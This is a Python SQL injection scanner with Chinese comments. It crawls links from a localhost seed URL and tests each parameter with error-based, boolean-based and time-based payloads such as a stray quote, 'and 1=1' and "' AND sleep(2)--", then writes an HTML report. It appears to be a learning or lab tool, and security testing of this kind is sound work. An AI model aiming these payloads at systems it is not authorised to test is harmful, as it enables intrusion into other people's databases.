# -*- coding: utf-8 -*-
import requests
import os
import time
from urllib.parse import urljoin, urlparse, parse_qs
from bs4 import BeautifulSoup

# ================= 配置区 =================
# 扫描模式：
#   MODE = "crawl"  → 从种子 URL 爬取链接（默认）
#   MODE = "direct" → 直接测试下面指定的 TARGET_URL 和 TARGET_PARAMS
MODE = "crawl"   # 这里改为 "direct"

# --- 爬虫模式配置 ---
START_URL = "http://127.0.0.1:5000"

# --- 直测模式配置（当 MODE = "direct" 时使用）---
TARGET_URL = "http://127.0.0.1:5000"
TARGET_PARAMS = {"id": "1"}   # 参数名和原始正常值

TIMEOUT = 10
# ==========================================


def crawl_links(base_url):
    """爬虫模式：提取同域名下所有带参数的链接"""
    print(f"[*] 正在爬取种子 URL: {base_url}")
    try:
        resp = requests.get(base_url, timeout=TIMEOUT)
    except Exception as e:
        print(f"[-] 无法访问种子 URL: {e}")
        return []

    soup = BeautifulSoup(resp.text, 'html.parser')
    links = []
    base_domain = urlparse(base_url).netloc

    for a_tag in soup.find_all('a', href=True):
        href = a_tag['href']
        full_url = urljoin(base_url, href)
        parsed = urlparse(full_url)

        if parsed.netloc != base_domain:
            continue
        if not parsed.query:
            continue

        params = parse_qs(parsed.query)
        params_single = {k: v[0] if isinstance(v, list) else v for k, v in params.items()}

        links.append({
            "url": full_url.split('?')[0],
            "params": params_single,
            "param_names": list(params_single.keys())
        })

    # 去重
    unique_links = []
    seen = set()
    for link in links:
        key = link['url'] + ''.join(sorted(link['param_names']))
        if key not in seen:
            seen.add(key)
            unique_links.append(link)

    print(f"[+] 共发现 {len(unique_links)} 个可测试的注入点。\n")
    return unique_links
def test_injection(target_url, param_name, original_value):
    """对单个参数进行注入检测"""
    result = {
        "url": target_url,
        "param": param_name,
        "error_based": False,
        "boolean_based": False,
        "time_based": False,
        "injection_type": None,
        "error_payload": None,
        "boolean_payload": None,
        "time_payload": None
    }

    def make_params(payload_value):
        return {param_name: payload_value}

    numeric_payloads = {
        "error": original_value + "'",
        "boolean_true": original_value + " and 1=1",
        "boolean_false": original_value + " and 1=2",
        "time": original_value + "' AND sleep(2)--"
    }
    string_payloads = {
        "error": original_value + "'",
        "boolean_true": original_value + "' and '1'='1",
        "boolean_false": original_value + "' and '1'='2",
        "time": original_value + "' AND sleep(2)--"
    }

    for p_type, payloads in [("numeric", numeric_payloads), ("string", string_payloads)]:
        try:
            resp = requests.get(target_url, params=make_params(payloads["error"]), timeout=TIMEOUT)
            error_keywords = ["sqlite3", "SQL Error", "OperationalError", "syntax", "mysql", "ODBC", "You have an error in your SQL syntax"]
            for kw in error_keywords:
                if kw.lower() in resp.text.lower():
                    if not result["error_based"]:
                        result["error_based"] = True
                        result["injection_type"] = p_type
                        result["error_payload"] = payloads["error"]
                    break
        except:
            pass

        try:
            resp_true = requests.get(target_url, params=make_params(payloads["boolean_true"]), timeout=TIMEOUT)
            resp_false = requests.get(target_url, params=make_params(payloads["boolean_false"]), timeout=TIMEOUT)
            len_true = len(resp_true.text)
            len_false = len(resp_false.text)
            if len_true > 0:
                diff_ratio = abs(len_true - len_false) / len_true
                if diff_ratio > 0.1:
                    if not result["boolean_based"]:
                        result["boolean_based"] = True
                        result["injection_type"] = p_type
                        result["boolean_payload"] = f"{payloads['boolean_true']} / {payloads['boolean_false']}"
        except:
            pass

        try:
            start = time.time()
            requests.get(target_url, params=make_params(original_value), timeout=TIMEOUT)
            normal_time = time.time() - start
        except:
            normal_time = 0.1

        try:
            start = time.time()
            requests.get(target_url, params=make_params(payloads["time"]), timeout=TIMEOUT)
            elapsed = time.time() - start
            if elapsed > normal_time + 1.5:
                if not result["time_based"]:
                    result["time_based"] = True
                    result["injection_type"] = p_type if not result["injection_type"] else result["injection_type"]
                    result["time_payload"] = payloads["time"]
        except:
            pass

    return result
def generate_html_report(results, output_path):
    """生成 HTML 报告"""
    html = """
    <html>
    <head><title>SQL Injection Scan Report</title></head>
    <body>
    <h1>SQL Injection Scan Report</h1>
    <table border="1" cellpadding="8" style="border-collapse: collapse;">
    <tr><th>URL</th><th>Parameter</th><th>Type</th><th>Error-based</th><th>Boolean-based</th><th>Time-based</th></tr>
    """
    for r in results:
        inj_type = r['injection_type'] if r['injection_type'] else "N/A"
        error_str = f"Yes (Payload: {r['error_payload']})" if r['error_based'] else "No"
        bool_str = f"Yes (Payload: {r['boolean_payload']})" if r['boolean_based'] else "No"
        time_str = f"Yes (Payload: {r['time_payload']})" if r['time_based'] else "No"
        html += f"""
        <tr>
            <td>{r['url']}</td>
            <td>{r['param']}</td>
            <td>{inj_type}</td>
            <td>{error_str}</td>
            <td>{bool_str}</td>
            <td>{time_str}</td>
        </tr>
        """
    html += "</table></body></html>"

    with open(output_path, "w", encoding="utf-8") as f:
        f.write(html)
    print(f"[*] HTML 报告已生成: {output_path}")


def main():
    print(f"[+] 扫描器启动，模式: {MODE}")

    all_results = []
    links = []

    if MODE == "crawl":
        links = crawl_links(START_URL)
        if not links:
            print("[-] 未发现任何带参数的链接，扫描结束。")
            return
    elif MODE == "direct":
        # 直接构造一个测试任务
        links.append({
            "url": TARGET_URL,
            "params": TARGET_PARAMS,
            "param_names": list(TARGET_PARAMS.keys())
        })
    else:
        print("[-] 无效的 MODE 配置，请设置为 'crawl' 或 'direct'")
        return

    # 遍历测试
    for link in links:
        base_url = link['url']
        for param_name, original_value in link['params'].items():
            print(f"\n[*] 正在测试: {base_url}?{param_name}={original_value}")
            res = test_injection(base_url, param_name, original_value)
            all_results.append(res)

            if res['error_based']:
                print(f"    [!!!] 报错注入 ({res['injection_type']}): {res['error_payload']}")
            if res['boolean_based']:
                print(f"    [!!!] 布尔盲注 ({res['injection_type']}): {res['boolean_payload']}")
            if res['time_based']:
                print(f"    [!!!] 时间盲注 ({res['injection_type']}): {res['time_payload']}")
            if not (res['error_based'] or res['boolean_based'] or res['time_based']):
                print("    [-] 未发现漏洞")

    # 生成报告
    report_path = os.path.join(os.path.dirname(__file__), "scan_report.html")
    generate_html_report(all_results, report_path)

    # 控制台总结
    print("\n" + "=" * 50)
    print("📋 扫描结果汇总")
    print("=" * 50)
    for r in all_results:
        vuln_types = []
        if r['error_based']:
            vuln_types.append("报错注入")
        if r['boolean_based']:
            vuln_types.append("布尔盲注")
        if r['time_based']:
            vuln_types.append("时间盲注")
        status = "、".join(vuln_types) if vuln_types else "未发现漏洞"
        print(f"• {r['url']}?{r['param']}=xxx")
        print(f"  └─ 存在: {status}")
    print("=" * 50)

    total = len(all_results)
    vuln_count = sum(1 for r in all_results if r['error_based'] or r['boolean_based'] or r['time_based'])
    print(f"\n[+] 扫描完成。共测试 {total} 个参数，发现漏洞 {vuln_count} 处。")


if __name__ == "__main__":
    main()